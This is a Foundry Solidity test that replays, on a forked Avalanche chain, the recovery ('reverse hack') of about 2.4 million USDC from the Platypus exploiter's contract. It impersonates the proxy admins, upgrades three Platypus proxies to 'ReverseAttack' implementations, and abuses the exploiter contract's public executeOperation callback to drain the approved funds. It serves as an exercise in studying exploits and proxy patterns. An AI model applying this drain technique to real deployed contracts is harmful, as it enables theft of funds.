// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {Test, console} from "forge-std/Test.sol";
import "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {PlatypusMasterReverseAttack_Proxy, PlatypusTreasuryReverseAttack_Proxy, PlatypusPoolReverseAttack_Proxy} from "../../src/Platypus/PlatypusReverseAttack_Proxy.sol";
import {PlatypusAttack} from "../../src/Platypus/PlatypusAttack.sol";

interface IPool {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function token0() external view returns (address);
    function token1() external view returns (address);

}

interface IAaveLendingPool {
   function flashLoan(
       address receiverAddress,
       address[] calldata assets,
       uint256[] calldata amounts,
       uint256[] calldata modes,
       address onBehalfOf,
       bytes calldata params,
       uint16 referralCode
   ) external;
}

interface IReverseHack {
  function run(
    address[] calldata assets,
    uint256[] calldata amounts,
    uint256[] calldata premiums,
    address initiator,
    bytes calldata params
  ) external returns (bool);
}

interface IplatypusUpgradableProxy {
    function upgradeToAndCall(address newImplementation, bytes calldata data) external;
    function upgradeTo(address newImplementation) external;
    function implementation() external returns (address);
    function initialize(address proposer) external;
}

interface IExploiter {
//   function executeOperation(
//     address[] calldata assets,
//     uint256[] calldata amounts,
//     uint256[] calldata premiums,
//     address initiator,
//     bytes calldata params
//   ) external returns (bool);
function executeOperation(
    address assets,
    uint256 amounts,
    uint256 premiums,
    address initiator,
    bytes calldata params
  ) external returns (bool);
}

contract platypusReverseHackTest is Test {

    IExploiter Exploiter = IExploiter(0x67AfDD6489D40a01DaE65f709367E1b1D18a5322); // The actual attacker contract address
    IERC20 constant USDC = IERC20(0xB97EF9Ef8734C71904D8002F8b6Bc66Dd9c48a6E);
    // platypusPool PLATYPUS_POOL = platypusPool(0x66357dCaCe80431aee0A7507e2E361B7e2402370);
    IplatypusUpgradableProxy MASTER_PLATYPUS = IplatypusUpgradableProxy(0xfF6934aAC9C94E1C39358D4fDCF70aeca77D0AB0);
    IplatypusUpgradableProxy PLATYPUS_TREASURE = IplatypusUpgradableProxy(0x061da45081ACE6ce1622b9787b68aa7033621438);
    IplatypusUpgradableProxy PLATYPUS_POOL = IplatypusUpgradableProxy(0x66357dCaCe80431aee0A7507e2E361B7e2402370);

    address Savior = makeAddr("Savior");

    modifier checkSolvedByPlayer() {
        vm.startPrank(Savior, Savior);
        _;
        vm.stopPrank();
        _isSolved();
    }

    function setUp() public {
        // vm.createSelectFork((vm.envString("AVAX_FORKING_URL")), 26381254); //one block before the actual recovery/reverse hack - oh you know what I think the "upgraded" reverse hack implementation was already done just the actual Tx wasn't sent yet
        vm.createSelectFork((vm.envString("AVAX_FORKING_URL")), 26343614); //one block after the actual hack (so before the reverse hack)
    }

    function test_initialState() public view {
        assertEq(USDC.balanceOf(Savior), 0, "Savior should have no USDC");
        assertGt(USDC.balanceOf(address(Exploiter)), 2_400_000*1e6, "Exploiter should have all the USDC");
    }

    // I believe the reversehack functioned on the basis of the attacker's public ExecuteOperation for the aave flashloan
    // Since the attacker approves the pool to spend USDC, they "upgraded" the pool (since its a proxy), and essentially returned 
    // true or 0 for all called functions. By the end of the tx, the exploiter logic had approved them for USDC, so they could 
    // transfer back and recover all the USDC from the attacker. The attacker only approves the caller for USDC though, which is 
    // why that was the only token that was recovered
    
    function test_ReverseHack() public checkSolvedByPlayer{
        console.log("Saviour address:", Savior);

        //read proxyAdmin directly from slot, isnce the external function requires isAdmin
        bytes32 adminSlot = bytes32(uint256(keccak256("eip1967.proxy.admin")) - 1); //taken from contract constructor
        console.logBytes32(adminSlot);
        bytes32 raw = vm.load(address(MASTER_PLATYPUS), adminSlot);
        // console.logBytes32(raw);


        address proxyAdmin = address(uint160(uint256(raw)));
        // console.log("Proxy Admin Address:", proxyAdmin);

        vm.stopPrank();
        vm.startPrank(proxyAdmin);
        console.log(MASTER_PLATYPUS.implementation());

        PlatypusMasterReverseAttack_Proxy reverseHack = new PlatypusMasterReverseAttack_Proxy(
        );

        MASTER_PLATYPUS.upgradeTo(
            address(reverseHack)
        );
        console.log("Contract address: ", address(reverseHack));
        console.log("New Master Implementation Address:", MASTER_PLATYPUS.implementation());
        vm.stopPrank();


        raw = vm.load(address(PLATYPUS_TREASURE), adminSlot);
        proxyAdmin = address(uint160(uint256(raw)));

        vm.startPrank(proxyAdmin);
        
        PlatypusTreasuryReverseAttack_Proxy reverseHackTreasury = new PlatypusTreasuryReverseAttack_Proxy(
            // address(Exploiter)
        );

        PLATYPUS_TREASURE.upgradeTo(
            address(reverseHackTreasury)
        );
        console.log("Contract address: ", address(reverseHackTreasury));
        console.log("New Treasury Implementation Address:", PLATYPUS_TREASURE.implementation());
        vm.stopPrank();
        raw = vm.load(address(PLATYPUS_POOL), adminSlot);
        proxyAdmin = address(uint160(uint256(raw)));

        vm.startPrank(proxyAdmin);

        PlatypusPoolReverseAttack_Proxy reverseHackPool = new PlatypusPoolReverseAttack_Proxy();

        PLATYPUS_POOL.upgradeTo(
            address(reverseHackPool)
        );

        console.log("Contract address: ", address(reverseHackPool));
        console.log("New Pool Implementation Address:", PLATYPUS_POOL.implementation());
        vm.stopPrank();

        vm.startPrank(Savior);

        PLATYPUS_POOL.initialize(Savior); //for USDC transfer I think they just hardcoded their address but whatever, it was another good exercise in proxy patterns & storage

        
        address[] memory assets = new address[](1);
        assets[0] = address(USDC);
        uint256[] memory amounts = new uint256[](1);
        // amounts[0] = USDC.balanceOf(address(Exploiter));
        amounts[0] = 0;
        uint256[] memory premiums = new uint256[](1);
        premiums[0] = 0;
        // address initiator = address(0x959951c51b3e4B4eaa55a13D1d761e14Ad0A1d6a);
        // address initiator = address(this); // Use the correct exploiter address
        address initiator = address(Exploiter);
        // address initiator = address(0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266);
        // bytes memory params = "";

        // PlatypusAtack attack = new PlatypusAtack(
        //     // address(Exploiter)
        // );

        // attack.executeOperation(assets, amounts, premiums, initiator, "");
        // console.log("Exploiter USDC:", USDC.balanceOf(address(Exploiter)));
        // console.log("Exploiter->POOL allowance:", USDC.allowance(address(Exploiter), address(PLATYPUS_POOL)));

        // Exploiter.executeOperation(
        //     assets,
        //     amounts,
        //     premiums,
        //     initiator,
        //     ""
        // );

        //WOW i dont know why this exploiter was setup like that... pretty sure that is SO WRONG it should be an array of assets, amounts, and premiums
        //and it really screwed me up for a while
        Exploiter.executeOperation(
            address(USDC),
            0,
            0,
            initiator, //in the real transaction not sure where "0xf39fd6e51aad88f6f4ce6ab8827279cfffb92266" came from.. I don't think thats even a "address(this)"
            ""
        );

    }

    function _isSolved() internal view {
        // Check if the Savior has the USDC balance
        assertGt(USDC.balanceOf(Savior), 2_400_000*1e6, "Savior should have all the USDC after the reverse hack");
        assertEq(USDC.balanceOf(address(Exploiter)), 0, "Exploiter should have no USDC after the reverse hack");
    }

}
